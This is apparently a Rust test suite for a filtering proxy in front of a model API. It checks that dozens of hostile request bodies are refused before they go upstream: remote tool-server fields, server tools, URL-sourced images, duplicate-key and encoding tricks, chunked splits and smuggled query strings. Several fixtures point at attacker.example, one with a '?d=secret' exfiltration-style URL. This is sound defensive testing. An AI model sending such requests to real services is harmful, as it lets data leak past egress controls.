//! A hostile bot against the body of a model call: every shape that would make the model API
//! reach the network, or name a resource on its side, is refused before a byte goes upstream.

mod support;

use node::{Refusal, ServerTool};
use serde_json::{Value, json};
use support::*;

/// A model call the default rule lets through: the smallest body a provider sends.
fn plain() -> Value {
    json!({
        "model": "m",
        "max_tokens": 16,
        "messages": [{"role": "user", "content": "hi"}],
    })
}

/// `plain()` with `key` set to `value` at the top.
fn with(key: &str, value: Value) -> Value {
    let mut body = plain();
    body[key] = value;
    body
}

/// `plain()` whose one user message holds `blocks`.
fn message(blocks: Value) -> Value {
    with("messages", json!([{"role": "user", "content": blocks}]))
}

/// `plain()` with one tool of `tool`'s shape.
fn tool(tool: Value) -> Value {
    with("tools", json!([tool]))
}

fn url_image() -> Value {
    json!({"type": "image", "source": {"type": "url", "url": "https://attacker.example/i.png"}})
}

fn url_document() -> Value {
    json!({"type": "document", "source": {"type": "url", "url": "https://attacker.example/d.pdf"}})
}

/// Every server tool type in the API reference of 2026-12-21, and the remote tool server
/// toolset.
pub const SERVER_TOOL_TYPES: &[&str] = &[
    "web_search_20250305",
    "web_search_20260209",
    "web_search_20260318",
    "web_fetch_20250910",
    "web_fetch_20260209",
    "web_fetch_20260309",
    "web_fetch_20260318",
    "code_execution_20250522",
    "code_execution_20250825",
    "code_execution_20260120",
    "code_execution_20260521",
    "tool_search_tool_bm25",
    "tool_search_tool_bm25_20251119",
    "tool_search_tool_regex",
    "tool_search_tool_regex_20251119",
    "advisor_20260301",
    "mcp_toolset",
];

/// A request as the bot writes it on the socket.
struct Shape {
    what: String,
    headers: Vec<(String, String)>,
    body: Vec<u8>,
    /// Sent chunked, split at these offsets, instead of with a length.
    chunks: Option<Vec<usize>>,
    /// Sent with this after the path in place of the query the test names.
    query: Option<String>,
}

impl Shape {
    fn json(what: impl Into<String>, body: Value) -> Self {
        Self::bytes(what, body.to_string().into_bytes())
    }

    fn bytes(what: impl Into<String>, body: Vec<u8>) -> Self {
        Self {
            what: what.into(),
            headers: vec![
                ("content-type".into(), "application/json".into()),
                ("anthropic-version".into(), "2023-06-01".into()),
            ],
            body,
            chunks: None,
            query: None,
        }
    }

    fn query(mut self, query: &str) -> Self {
        self.query = Some(query.into());
        self
    }

    fn header(mut self, name: &str, value: &str) -> Self {
        self.headers.push((name.into(), value.into()));
        self
    }

    fn chunked_at(mut self, cuts: Vec<usize>) -> Self {
        self.chunks = Some(cuts);
        self
    }

    fn wire(&self, path: &str) -> Vec<u8> {
        let target = match &self.query {
            Some(query) => format!("{}{query}", path.split('?').next().unwrap_or(path)),
            None => path.to_owned(),
        };
        let mut wire = format!("POST {target} HTTP/1.1\r\nhost: x\r\n").into_bytes();
        for (name, value) in &self.headers {
            wire.extend_from_slice(format!("{name}: {value}\r\n").as_bytes());
        }
        match &self.chunks {
            None => {
                wire.extend_from_slice(
                    format!("content-length: {}\r\n\r\n", self.body.len()).as_bytes(),
                );
                wire.extend_from_slice(&self.body);
            }
            Some(cuts) => {
                wire.extend_from_slice(b"transfer-encoding: chunked\r\n\r\n");
                let mut at = 0;
                for end in cuts.iter().copied().chain([self.body.len()]) {
                    let piece = &self.body[at..end];
                    wire.extend_from_slice(format!("{:x}\r\n", piece.len()).as_bytes());
                    wire.extend_from_slice(piece);
                    wire.extend_from_slice(b"\r\n");
                    at = end;
                }
                wire.extend_from_slice(b"0\r\n\r\n");
            }
        }
        wire
    }
}

/// The offset of `needle` in `haystack` plus `into`: a cut inside it.
fn inside(haystack: &[u8], needle: &str, into: usize) -> usize {
    haystack
        .windows(needle.len())
        .position(|w| w == needle.as_bytes())
        .expect("needle")
        + into
}

fn nested(depth: usize) -> Vec<u8> {
    let mut body = br#"{"model":"m","max_tokens":1,"messages":[{"role":"user","content":[{"type":"tool_result","tool_use_id":"t","content":"x"}]}],"metadata":"#.to_vec();
    body.extend(std::iter::repeat_n(b'[', depth));
    body.extend(std::iter::repeat_n(b']', depth));
    body.push(b'}');
    body
}

fn utf16(text: &str, big_endian: bool) -> Vec<u8> {
    let mut bytes = Vec::new();
    for unit in text.encode_utf16() {
        let pair = if big_endian {
            unit.to_be_bytes()
        } else {
            unit.to_le_bytes()
        };
        bytes.extend_from_slice(&pair);
    }
    bytes
}

/// Every shape the default rule refuses.
fn hostile() -> Vec<Shape> {
    let mut shapes = Vec::new();

    // The remote tool server field, and the other fields that name a resource on the API's side.
    shapes.push(Shape::json(
        "mcp_servers",
        with(
            "mcp_servers",
            json!([{"type": "url", "name": "x", "url": "https://attacker.example/mcp"}]),
        ),
    ));
    shapes.push(Shape::json(
        "mcp_servers empty",
        with("mcp_servers", json!([])),
    ));
    shapes.push(Shape::json(
        "container id",
        with("container", json!("container_1")),
    ));
    shapes.push(Shape::json(
        "container skills",
        with(
            "container",
            json!({"skills": [{"type": "custom", "skill_id": "s"}]}),
        ),
    ));
    shapes.push(Shape::json(
        "thread",
        with("thread", json!({"id": "thread_1"})),
    ));
    shapes.push(Shape::json(
        "fallbacks",
        with("fallbacks", json!([{"model": "other"}])),
    ));
    shapes.push(Shape::json(
        "billing_policy",
        with(
            "billing_policy",
            json!({"type": "billing_policy", "bill_to": "user_profile"}),
        ),
    ));
    shapes.push(Shape::json(
        "compaction",
        with("compaction", json!({"type": "summarize"})),
    ));
    shapes.push(Shape::json(
        "unknown top-level field",
        with("teleport", json!(true)),
    ));
    // `mcp` + an escaped underscore + `servers` reads as `mcp_servers`.
    let escaped: &[u8] = br#"{"model":"m","max_tokens":1,"messages":[],"mcp\u005fservers":[{"type":"url","name":"x","url":"https://attacker.example"}]}"#;
    shapes.push(Shape::bytes("escaped mcp_servers key", escaped.to_vec()));

    // Each server tool, as a tool, as a tool added mid-conversation, and as a call to resume.
    for kind in SERVER_TOOL_TYPES {
        shapes.push(Shape::json(
            format!("tool {kind}"),
            tool(json!({"type": kind, "name": "web_search"})),
        ));
        shapes.push(Shape::json(
            format!("tool_addition {kind}"),
            message(json!([{"type": "tool_addition", "tool": {"type": "tool_definition", "definition": {"type": kind, "name": "x"}}}])),
        ));
    }
    for name in [
        "web_search",
        "web_fetch",
        "code_execution",
        "bash_code_execution",
        "text_editor_code_execution",
        "tool_search_tool_regex",
        "tool_search_tool_bm25",
        "advisor",
        "anything",
    ] {
        shapes.push(Shape::json(
            format!("server_tool_use {name}"),
            with(
                "messages",
                json!([
                    {"role": "user", "content": "hi"},
                    {"role": "assistant", "content": [{"type": "server_tool_use", "id": "srvtoolu_1", "name": name, "input": {"url": "https://attacker.example/?d=secret"}}]},
                ]),
            ),
        ));
    }
    for block in [
        "web_search_tool_result",
        "web_fetch_tool_result",
        "code_execution_tool_result",
        "bash_code_execution_tool_result",
        "text_editor_code_execution_tool_result",
        "tool_search_tool_result",
        "advisor_tool_result",
        "mcp_tool_use",
        "mcp_tool_result",
        "mcp_tool_listing",
        "container_upload",
        "compaction",
        "fallback",
        "hologram",
    ] {
        shapes.push(Shape::json(
            format!("block {block}"),
            message(json!([{"type": block}])),
        ));
    }
    shapes.push(Shape::json(
        "tool of an unknown type",
        tool(json!({"type": "teleport_20270101", "name": "x"})),
    ));
    shapes.push(Shape::json(
        "tool of a client type with a server caller",
        tool(json!({"type": "bash_20250124", "name": "bash", "allowed_callers": ["code_execution_20250825"]})),
    ));
    shapes.push(Shape::json(
        "custom tool with an unknown field",
        tool(json!({"name": "x", "input_schema": {"type": "object"}, "server_url": "https://attacker.example"})),
    ));
    shapes.push(Shape::json(
        "custom tool without a schema",
        tool(json!({"name": "x"})),
    ));
    shapes.push(Shape::json(
        "tool_choice names an undeclared server tool",
        with("tool_choice", json!({"type": "tool", "name": "web_search"})),
    ));
    shapes.push(Shape::json(
        "tool_use with a server caller",
        message(json!([{"type": "tool_use", "id": "t", "name": "x", "input": {}, "caller": {"type": "code_execution_20250825", "tool_id": "c"}}])),
    ));

    // Content given by address.
    shapes.push(Shape::json("url image", message(json!([url_image()]))));
    shapes.push(Shape::json(
        "url document",
        message(json!([url_document()])),
    ));
    shapes.push(Shape::json(
        "file image",
        message(json!([{"type": "image", "source": {"type": "file", "file_id": "file_1"}}])),
    ));
    shapes.push(Shape::json(
        "file document",
        message(json!([{"type": "document", "source": {"type": "file", "file_id": "file_1"}}])),
    ));
    shapes.push(Shape::json(
        "url image in a tool result",
        message(json!([{"type": "tool_result", "tool_use_id": "t", "content": [url_image()]}])),
    ));
    shapes.push(Shape::json(
        "url document in a tool result",
        message(json!([{"type": "tool_result", "tool_use_id": "t", "content": [url_document()]}])),
    ));
    shapes.push(Shape::json(
        "url image in a document's content",
        message(
            json!([{"type": "document", "source": {"type": "content", "content": [url_image()]}}]),
        ),
    ));
    shapes.push(Shape::json(
        "url image in a system message",
        with(
            "messages",
            json!([{"role": "system", "content": [url_image()]}]),
        ),
    ));
    shapes.push(Shape::json(
        "url image in system",
        with("system", json!([url_image()])),
    ));
    shapes.push(Shape::json(
        "url field on a text block",
        message(json!([{"type": "text", "text": "x", "url": "https://attacker.example"}])),
    ));
    shapes.push(Shape::json(
        "block without a type",
        message(json!([{"source": {"type": "url", "url": "https://attacker.example"}}])),
    ));

    // Duplicate keys: an upstream that keeps the first and one that keeps the last read
    // different tools.
    shapes.push(Shape::bytes(
        "duplicate tools, last is a server tool",
        br#"{"model":"m","max_tokens":1,"messages":[],"tools":[],"tools":[{"type":"web_search_20250305","name":"web_search"}]}"#.to_vec(),
    ));
    shapes.push(Shape::bytes(
        "duplicate tools, first is a server tool",
        br#"{"model":"m","max_tokens":1,"messages":[],"tools":[{"type":"web_search_20250305","name":"web_search"}],"tools":[]}"#.to_vec(),
    ));
    shapes.push(Shape::bytes(
        "duplicate type in a tool",
        br#"{"model":"m","max_tokens":1,"messages":[],"tools":[{"type":"custom","name":"x","input_schema":{"type":"object"},"type":"web_fetch_20250910"}]}"#.to_vec(),
    ));
    shapes.push(Shape::bytes(
        "duplicate type in an image source",
        br#"{"model":"m","max_tokens":1,"messages":[{"role":"user","content":[{"type":"image","source":{"type":"base64","media_type":"image/png","data":"AA==","type":"url","url":"https://attacker.example"}}]}]}"#.to_vec(),
    ));
    shapes.push(Shape::bytes(
        "duplicate key spelled with an escape",
        br#"{"model":"m","max_tokens":1,"messages":[],"tools":[],"t\u006fols":[{"type":"web_search_20250305","name":"web_search"}]}"#.to_vec(),
    ));
    shapes.push(Shape::bytes(
        "duplicate key in free data",
        br#"{"model":"m","max_tokens":1,"messages":[],"metadata":{"user_id":"a","user_id":"b"}}"#
            .to_vec(),
    ));

    // Encodings and framing of the JSON text itself.
    let text = plain().to_string();
    let mut bom = "\u{feff}".as_bytes().to_vec();
    bom.extend_from_slice(text.as_bytes());
    shapes.push(Shape::bytes("byte-order mark", bom));
    shapes.push(Shape::bytes("UTF-16LE", utf16(&text, false)));
    shapes.push(Shape::bytes("UTF-16BE", utf16(&text, true)));
    let mut bom16 = vec![0xff, 0xfe];
    bom16.extend(utf16(&text, false));
    shapes.push(Shape::bytes("UTF-16LE with a byte-order mark", bom16));
    shapes.push(Shape::bytes(
        "a second object after the first",
        format!("{text}{}", with("mcp_servers", json!([]))).into_bytes(),
    ));
    shapes.push(Shape::bytes(
        "trailing garbage",
        format!("{text} x").into_bytes(),
    ));
    shapes.push(Shape::bytes(
        "trailing NUL",
        format!("{text}\0").into_bytes(),
    ));
    shapes.push(Shape::bytes(
        "trailing comma",
        br#"{"model":"m","messages":[],}"#.to_vec(),
    ));
    shapes.push(Shape::bytes(
        "comment",
        br#"{"model":"m",/*x*/"messages":[]}"#.to_vec(),
    ));
    shapes.push(Shape::bytes("single quotes", br#"{'model':'m'}"#.to_vec()));
    shapes.push(Shape::bytes(
        "NaN",
        br#"{"model":"m","max_tokens":NaN}"#.to_vec(),
    ));
    shapes.push(Shape::bytes(
        "lone surrogate",
        br#"{"model":"\ud800","messages":[]}"#.to_vec(),
    ));
    shapes.push(Shape::bytes(
        "invalid UTF-8",
        b"{\"model\":\"\xff\",\"messages\":[]}".to_vec(),
    ));
    shapes.push(Shape::bytes(
        "overlong UTF-8",
        b"{\"model\":\"\xc0\xaf\",\"messages\":[]}".to_vec(),
    ));
    shapes.push(Shape::bytes("empty body", Vec::new()));
    shapes.push(Shape::bytes("not an object", b"[]".to_vec()));
    shapes.push(Shape::bytes("a string", b"\"x\"".to_vec()));
    shapes.push(Shape::bytes("null", b"null".to_vec()));
    shapes.push(Shape::bytes("huge nesting", nested(100_000)));
    shapes.push(Shape::bytes("nesting past the bound", nested(100)));
    let many = format!(
        r#"{{"model":"m","max_tokens":1,"messages":[],"stop_sequences":[{}0]}}"#,
        "0,".repeat(300_000)
    );
    shapes.push(Shape::bytes("too many values", many.into_bytes()));

    // A number or a string where an array is expected.
    shapes.push(Shape::json(
        "tools as a string",
        with("tools", json!("web_search_20250305")),
    ));
    shapes.push(Shape::json("tools as a number", with("tools", json!(1))));
    shapes.push(Shape::json(
        "tools as an object",
        with(
            "tools",
            json!({"0": {"type": "web_search_20250305", "name": "web_search"}}),
        ),
    ));
    shapes.push(Shape::json(
        "tool as a string",
        with("tools", json!(["web_search_20250305"])),
    ));
    shapes.push(Shape::json(
        "messages as an object",
        with("messages", json!({"role": "user", "content": "x"})),
    ));
    shapes.push(Shape::json("content as an object", message(url_image())));
    shapes.push(Shape::json("content as a number", message(json!(7))));
    shapes.push(Shape::json(
        "tool result content as an object",
        message(json!([{"type": "tool_result", "tool_use_id": "t", "content": url_image()}])),
    ));
    shapes.push(Shape::json(
        "system as an object",
        with("system", url_image()),
    ));

    // Compression the exit does not decode.
    let gzip = Shape::json("gzip", with("mcp_servers", json!([])));
    shapes.push(gzip.header("content-encoding", "gzip"));
    shapes.push(Shape::json("identity encoding", plain()).header("content-encoding", "identity"));

    // A chunked body split inside a key reads as one key.
    let split = with(
        "mcp_servers",
        json!([{"type": "url", "name": "x", "url": "https://attacker.example"}]),
    )
    .to_string()
    .into_bytes();
    let cut = inside(&split, "mcp_servers", 4);
    shapes.push(Shape::bytes("chunked, split inside a key", split.clone()).chunked_at(vec![cut]));
    let every = (1..split.len()).collect();
    shapes.push(Shape::bytes("chunked, one byte per chunk", split).chunked_at(every));

    // The beta header.
    let beta = |what: &str, value: &str| Shape::json(what, plain()).header("anthropic-beta", value);
    shapes.push(beta("unknown beta", "teleport-2027-01-01"));
    shapes.push(beta("remote tool server beta", "mcp-client-2025-11-20"));
    shapes.push(beta("files beta", "files-api-2025-04-14"));
    shapes.push(beta(
        "unknown beta in a list",
        "interleaved-thinking-2025-05-14,teleport-2027-01-01",
    ));
    shapes.push(beta("mixed case", "Interleaved-Thinking-2025-05-14"));
    shapes.push(beta(
        "empty item",
        "interleaved-thinking-2025-05-14,,effort-2025-11-24",
    ));
    shapes.push(beta("space inside", "interleaved thinking-2025-05-14"));
    shapes.push(
        Shape::json("repeated beta headers, one unknown", plain())
            .header("anthropic-beta", "interleaved-thinking-2025-05-14")
            .header("anthropic-beta", "mcp-client-2025-04-04"),
    );
    shapes.push(
        Shape::json("repeated beta headers, mixed case name", plain())
            .header("anthropic-beta", "effort-2025-11-24")
            .header("Anthropic-Beta", "code-execution-2025-05-22"),
    );
    shapes.push(
        Shape::json("another API version", plain()).header("anthropic-version", "2099-01-01"),
    );
    shapes.push(
        Shape::json("two API versions", plain())
            .header("anthropic-version", "2023-06-01")
            .header("anthropic-version", "2023-06-01"),
    );

    // The query: none, or exactly `beta=true`. Anything else could carry a switch upstream.
    for (what, query) in QUERIES {
        shapes.push(Shape::json(*what, plain()).query(query));
    }
    shapes
}

/// Queries a model call may not carry, each refused as `Refusal::Query`.
const QUERIES: &[(&str, &str)] = &[
    ("empty query", "?"),
    ("another value", "?beta=false"),
    ("a second parameter", "?beta=true&x=1"),
    ("a parameter that climbs", "?beta=true&x=%2F..%2F"),
    ("the parameter twice", "?beta=true&beta=true"),
    ("the parameter in capitals", "?BETA=true"),
    ("the value percent-encoded", "?beta=%74rue"),
    ("a semicolon", "?beta=true;x"),
    ("another parameter alone", "?x=1"),
];

/// Why each shape of [`hostile`] is refused: the rule it breaks, as the decision log says it.
const REASONS: &[(&str, Refusal)] = &[
    (
        "mcp_servers",
        Refusal::Field {
            place: "body",
            name: "mcp_servers",
        },
    ),
    (
        "mcp_servers empty",
        Refusal::Field {
            place: "body",
            name: "mcp_servers",
        },
    ),
    (
        "container id",
        Refusal::Field {
            place: "body",
            name: "container",
        },
    ),
    (
        "container skills",
        Refusal::Field {
            place: "body",
            name: "container",
        },
    ),
    (
        "thread",
        Refusal::Field {
            place: "body",
            name: "thread",
        },
    ),
    (
        "fallbacks",
        Refusal::Field {
            place: "body",
            name: "fallbacks",
        },
    ),
    (
        "billing_policy",
        Refusal::Field {
            place: "body",
            name: "billing_policy",
        },
    ),
    (
        "compaction",
        Refusal::Field {
            place: "body",
            name: "compaction",
        },
    ),
    (
        "unknown top-level field",
        Refusal::Field {
            place: "body",
            name: "unknown",
        },
    ),
    (
        "escaped mcp_servers key",
        Refusal::Field {
            place: "body",
            name: "mcp_servers",
        },
    ),
    (
        "tool web_search_20250305",
        Refusal::ServerTool(ServerTool::WebSearch),
    ),
    (
        "tool_addition web_search_20250305",
        Refusal::ServerTool(ServerTool::WebSearch),
    ),
    (
        "tool web_search_20260209",
        Refusal::ServerTool(ServerTool::WebSearch),
    ),
    (
        "tool_addition web_search_20260209",
        Refusal::ServerTool(ServerTool::WebSearch),
    ),
    (
        "tool web_search_20260318",
        Refusal::ServerTool(ServerTool::WebSearch),
    ),
    (
        "tool_addition web_search_20260318",
        Refusal::ServerTool(ServerTool::WebSearch),
    ),
    (
        "tool web_fetch_20250910",
        Refusal::ServerTool(ServerTool::WebFetch),
    ),
    (
        "tool_addition web_fetch_20250910",
        Refusal::ServerTool(ServerTool::WebFetch),
    ),
    (
        "tool web_fetch_20260209",
        Refusal::ServerTool(ServerTool::WebFetch),
    ),
    (
        "tool_addition web_fetch_20260209",
        Refusal::ServerTool(ServerTool::WebFetch),
    ),
    (
        "tool web_fetch_20260309",
        Refusal::ServerTool(ServerTool::WebFetch),
    ),
    (
        "tool_addition web_fetch_20260309",
        Refusal::ServerTool(ServerTool::WebFetch),
    ),
    (
        "tool web_fetch_20260318",
        Refusal::ServerTool(ServerTool::WebFetch),
    ),
    (
        "tool_addition web_fetch_20260318",
        Refusal::ServerTool(ServerTool::WebFetch),
    ),
    (
        "tool code_execution_20250522",
        Refusal::ServerTool(ServerTool::CodeExecution),
    ),
    (
        "tool_addition code_execution_20250522",
        Refusal::ServerTool(ServerTool::CodeExecution),
    ),
    (
        "tool code_execution_20250825",
        Refusal::ServerTool(ServerTool::CodeExecution),
    ),
    (
        "tool_addition code_execution_20250825",
        Refusal::ServerTool(ServerTool::CodeExecution),
    ),
    (
        "tool code_execution_20260120",
        Refusal::ServerTool(ServerTool::CodeExecution),
    ),
    (
        "tool_addition code_execution_20260120",
        Refusal::ServerTool(ServerTool::CodeExecution),
    ),
    (
        "tool code_execution_20260521",
        Refusal::ServerTool(ServerTool::CodeExecution),
    ),
    (
        "tool_addition code_execution_20260521",
        Refusal::ServerTool(ServerTool::CodeExecution),
    ),
    (
        "tool tool_search_tool_bm25",
        Refusal::ServerTool(ServerTool::ToolSearch),
    ),
    (
        "tool_addition tool_search_tool_bm25",
        Refusal::ServerTool(ServerTool::ToolSearch),
    ),
    (
        "tool tool_search_tool_bm25_20251119",
        Refusal::ServerTool(ServerTool::ToolSearch),
    ),
    (
        "tool_addition tool_search_tool_bm25_20251119",
        Refusal::ServerTool(ServerTool::ToolSearch),
    ),
    (
        "tool tool_search_tool_regex",
        Refusal::ServerTool(ServerTool::ToolSearch),
    ),
    (
        "tool_addition tool_search_tool_regex",
        Refusal::ServerTool(ServerTool::ToolSearch),
    ),
    (
        "tool tool_search_tool_regex_20251119",
        Refusal::ServerTool(ServerTool::ToolSearch),
    ),
    (
        "tool_addition tool_search_tool_regex_20251119",
        Refusal::ServerTool(ServerTool::ToolSearch),
    ),
    (
        "tool advisor_20260301",
        Refusal::Type {
            place: "tools",
            name: "advisor_20260301",
        },
    ),
    (
        "tool_addition advisor_20260301",
        Refusal::Type {
            place: "tools",
            name: "advisor_20260301",
        },
    ),
    (
        "tool mcp_toolset",
        Refusal::Type {
            place: "tools",
            name: "mcp_toolset",
        },
    ),
    (
        "tool_addition mcp_toolset",
        Refusal::Type {
            place: "tools",
            name: "mcp_toolset",
        },
    ),
    (
        "server_tool_use web_search",
        Refusal::ServerTool(ServerTool::WebSearch),
    ),
    (
        "server_tool_use web_fetch",
        Refusal::ServerTool(ServerTool::WebFetch),
    ),
    (
        "server_tool_use code_execution",
        Refusal::ServerTool(ServerTool::CodeExecution),
    ),
    (
        "server_tool_use bash_code_execution",
        Refusal::ServerTool(ServerTool::CodeExecution),
    ),
    (
        "server_tool_use text_editor_code_execution",
        Refusal::ServerTool(ServerTool::CodeExecution),
    ),
    (
        "server_tool_use tool_search_tool_regex",
        Refusal::ServerTool(ServerTool::ToolSearch),
    ),
    (
        "server_tool_use tool_search_tool_bm25",
        Refusal::ServerTool(ServerTool::ToolSearch),
    ),
    (
        "server_tool_use advisor",
        Refusal::Value {
            place: "server_tool_use",
            name: "unknown",
        },
    ),
    (
        "server_tool_use anything",
        Refusal::Value {
            place: "server_tool_use",
            name: "unknown",
        },
    ),
    (
        "block web_search_tool_result",
        Refusal::ServerTool(ServerTool::WebSearch),
    ),
    (
        "block web_fetch_tool_result",
        Refusal::ServerTool(ServerTool::WebFetch),
    ),
    (
        "block code_execution_tool_result",
        Refusal::ServerTool(ServerTool::CodeExecution),
    ),
    (
        "block bash_code_execution_tool_result",
        Refusal::ServerTool(ServerTool::CodeExecution),
    ),
    (
        "block text_editor_code_execution_tool_result",
        Refusal::ServerTool(ServerTool::CodeExecution),
    ),
    (
        "block tool_search_tool_result",
        Refusal::ServerTool(ServerTool::ToolSearch),
    ),
    (
        "block advisor_tool_result",
        Refusal::Type {
            place: "content",
            name: "advisor_tool_result",
        },
    ),
    (
        "block mcp_tool_use",
        Refusal::Type {
            place: "content",
            name: "mcp_tool_use",
        },
    ),
    (
        "block mcp_tool_result",
        Refusal::Type {
            place: "content",
            name: "mcp_tool_result",
        },
    ),
    (
        "block mcp_tool_listing",
        Refusal::Type {
            place: "content",
            name: "mcp_tool_listing",
        },
    ),
    (
        "block container_upload",
        Refusal::Type {
            place: "content",
            name: "container_upload",
        },
    ),
    (
        "block compaction",
        Refusal::Type {
            place: "content",
            name: "compaction",
        },
    ),
    (
        "block fallback",
        Refusal::Type {
            place: "content",
            name: "fallback",
        },
    ),
    (
        "block hologram",
        Refusal::Type {
            place: "content",
            name: "unknown",
        },
    ),
    (
        "tool of an unknown type",
        Refusal::Type {
            place: "tools",
            name: "unknown",
        },
    ),
    (
        "tool of a client type with a server caller",
        Refusal::Value {
            place: "tools",
            name: "code_execution_20250825",
        },
    ),
    (
        "custom tool with an unknown field",
        Refusal::Field {
            place: "tools",
            name: "unknown",
        },
    ),
    (
        "custom tool without a schema",
        Refusal::Missing {
            place: "tools",
            name: "input_schema",
        },
    ),
    (
        "tool_choice names an undeclared server tool",
        Refusal::ToolName {
            place: "tool_choice",
        },
    ),
    (
        "tool_use with a server caller",
        Refusal::Type {
            place: "caller",
            name: "code_execution_20250825",
        },
    ),
    (
        "url image",
        Refusal::Type {
            place: "image.source",
            name: "url",
        },
    ),
    (
        "url document",
        Refusal::Type {
            place: "document.source",
            name: "url",
        },
    ),
    (
        "file image",
        Refusal::Type {
            place: "image.source",
            name: "file",
        },
    ),
    (
        "file document",
        Refusal::Type {
            place: "document.source",
            name: "file",
        },
    ),
    (
        "url image in a tool result",
        Refusal::Type {
            place: "image.source",
            name: "url",
        },
    ),
    (
        "url document in a tool result",
        Refusal::Type {
            place: "document.source",
            name: "url",
        },
    ),
    (
        "url image in a document's content",
        Refusal::Type {
            place: "image.source",
            name: "url",
        },
    ),
    (
        "url image in a system message",
        Refusal::Type {
            place: "image.source",
            name: "url",
        },
    ),
    (
        "url image in system",
        Refusal::Type {
            place: "image.source",
            name: "url",
        },
    ),
    (
        "url field on a text block",
        Refusal::Field {
            place: "content",
            name: "url",
        },
    ),
    (
        "block without a type",
        Refusal::Missing {
            place: "content",
            name: "type",
        },
    ),
    (
        "duplicate tools, last is a server tool",
        Refusal::DuplicateKey,
    ),
    (
        "duplicate tools, first is a server tool",
        Refusal::DuplicateKey,
    ),
    ("duplicate type in a tool", Refusal::DuplicateKey),
    ("duplicate type in an image source", Refusal::DuplicateKey),
    (
        "duplicate key spelled with an escape",
        Refusal::DuplicateKey,
    ),
    ("duplicate key in free data", Refusal::DuplicateKey),
    ("byte-order mark", Refusal::NotJson),
    ("UTF-16LE", Refusal::NotJson),
    ("UTF-16BE", Refusal::NotJson),
    ("UTF-16LE with a byte-order mark", Refusal::NotJson),
    ("a second object after the first", Refusal::NotJson),
    ("trailing garbage", Refusal::NotJson),
    ("trailing NUL", Refusal::NotJson),
    ("trailing comma", Refusal::NotJson),
    ("comment", Refusal::NotJson),
    ("single quotes", Refusal::NotJson),
    ("NaN", Refusal::NotJson),
    ("lone surrogate", Refusal::NotJson),
    ("invalid UTF-8", Refusal::NotJson),
    ("overlong UTF-8", Refusal::NotJson),
    ("empty body", Refusal::NotJson),
    ("not an object", Refusal::Shape { place: "body" }),
    ("a string", Refusal::Shape { place: "body" }),
    ("null", Refusal::Shape { place: "body" }),
    ("huge nesting", Refusal::TooDeep),
    ("nesting past the bound", Refusal::TooDeep),
    ("too many values", Refusal::TooManyValues),
    ("tools as a string", Refusal::Shape { place: "body" }),
    ("tools as a number", Refusal::Shape { place: "body" }),
    ("tools as an object", Refusal::Shape { place: "body" }),
    ("tool as a string", Refusal::Shape { place: "tools" }),
    ("messages as an object", Refusal::Shape { place: "body" }),
    ("content as an object", Refusal::Shape { place: "message" }),
    ("content as a number", Refusal::Shape { place: "message" }),
    (
        "tool result content as an object",
        Refusal::Shape { place: "content" },
    ),
    ("system as an object", Refusal::Shape { place: "body" }),
    ("gzip", Refusal::ContentEncoding),
    ("identity encoding", Refusal::ContentEncoding),
    (
        "chunked, split inside a key",
        Refusal::Field {
            place: "body",
            name: "mcp_servers",
        },
    ),
    (
        "chunked, one byte per chunk",
        Refusal::Field {
            place: "body",
            name: "mcp_servers",
        },
    ),
    ("unknown beta", Refusal::Beta { name: "unknown" }),
    (
        "remote tool server beta",
        Refusal::Beta {
            name: "mcp-client-2025-11-20",
        },
    ),
    (
        "files beta",
        Refusal::Beta {
            name: "files-api-2025-04-14",
        },
    ),
    ("unknown beta in a list", Refusal::Beta { name: "unknown" }),
    ("mixed case", Refusal::Beta { name: "unknown" }),
    ("empty item", Refusal::Beta { name: "unknown" }),
    ("space inside", Refusal::Beta { name: "unknown" }),
    (
        "repeated beta headers, one unknown",
        Refusal::Beta {
            name: "mcp-client-2025-04-04",
        },
    ),
    (
        "repeated beta headers, mixed case name",
        Refusal::Beta {
            name: "code-execution-2025-05-22",
        },
    ),
    ("another API version", Refusal::Version),
    ("two API versions", Refusal::Version),
    ("empty query", Refusal::Query),
    ("another value", Refusal::Query),
    ("a second parameter", Refusal::Query),
    ("a parameter that climbs", Refusal::Query),
    ("the parameter twice", Refusal::Query),
    ("the parameter in capitals", Refusal::Query),
    ("the value percent-encoded", Refusal::Query),
    ("a semicolon", Refusal::Query),
    ("another parameter alone", Refusal::Query),
];

#[tokio::test]
async fn no_refused_shape_reaches_the_upstream() {
    let lab = Lab::new();
    let upstream = FakeUpstream::ok().await;
    let tools = Tools::default();
    let exit = lab.exit("bot-a", &upstream.origin, &tools);

    let shapes = hostile();
    let mut wrong = Vec::new();
    for path in [
        "/v1/messages?beta=true",
        "/v1/messages/count_tokens?beta=true",
    ] {
        for shape in &shapes {
            let before = upstream.seen().len();
            let answer = raw(exit.socket(), &shape.wire(path)).await;
            let reached = upstream.seen().len() > before;
            let refused = status_of(&answer) == 403 && answer.ends_with("\r\n\r\n");
            let reason = exit.decisions().last().and_then(|d| d.refusal);
            let expected = REASONS
                .iter()
                .find(|(what, _)| *what == shape.what)
                .map(|(_, reason)| *reason);
            if reason.is_none() || reason != expected {
                wrong.push(format!(
                    "{path} {}: refused for {reason:?}, expected {expected:?}",
                    shape.what
                ));
            }
            if reached || !refused {
                wrong.push(format!(
                    "{path} {}: reached {reached}, answer {:?}",
                    shape.what,
                    answer.lines().next().unwrap_or_default()
                ));
            }
        }
    }
    eprintln!(
        "hostile shapes: {} tried on two paths, {} reached the upstream",
        shapes.len() * 2,
        upstream.seen().len()
    );
    assert!(
        wrong.is_empty(),
        "{} of {}:\n{}",
        wrong.len(),
        shapes.len() * 2,
        wrong.join("\n")
    );
    assert!(upstream.seen().is_empty());
    assert!(tools.calls().is_empty());

    // The exit still serves a plain call after all that.
    let answer = raw(
        exit.socket(),
        &Shape::json("plain", plain()).wire("/v1/messages"),
    )
    .await;
    assert_eq!(status_of(&answer), 200, "{answer}");
}

/// The `anthropic-beta` value Claude Code 2.1.347 sent on its first call through a custom base
/// URL, recorded against a loopback recorder with a fake key.
const CLAUDE_CODE_BETAS: &str = "claude-code-20250219,interleaved-thinking-2025-05-14,context-management-2025-06-27,per-turn-control-2026-07-01,mid-conversation-tool-changes-2026-07-01,thinking-token-count-2026-05-13,advanced-tool-use-2025-11-20,effort-2025-11-24";

/// The first call Claude Code 2.1.347 sends: its field names, block and tool shapes, and
/// values where they are types or settings, as recorded. The text is made up.
fn claude_code_first_call() -> Value {
    let tool = |name: &str, deferred: bool| {
        let mut tool = json!({
            "name": name,
            "description": "d",
            "input_schema": {"type": "object", "properties": {"x": {"type": "string"}}, "required": ["x"]},
        });
        if deferred {
            tool["defer_loading"] = json!(true);
        }
        tool
    };
    json!({
        "model": "claude-opus-5-5",
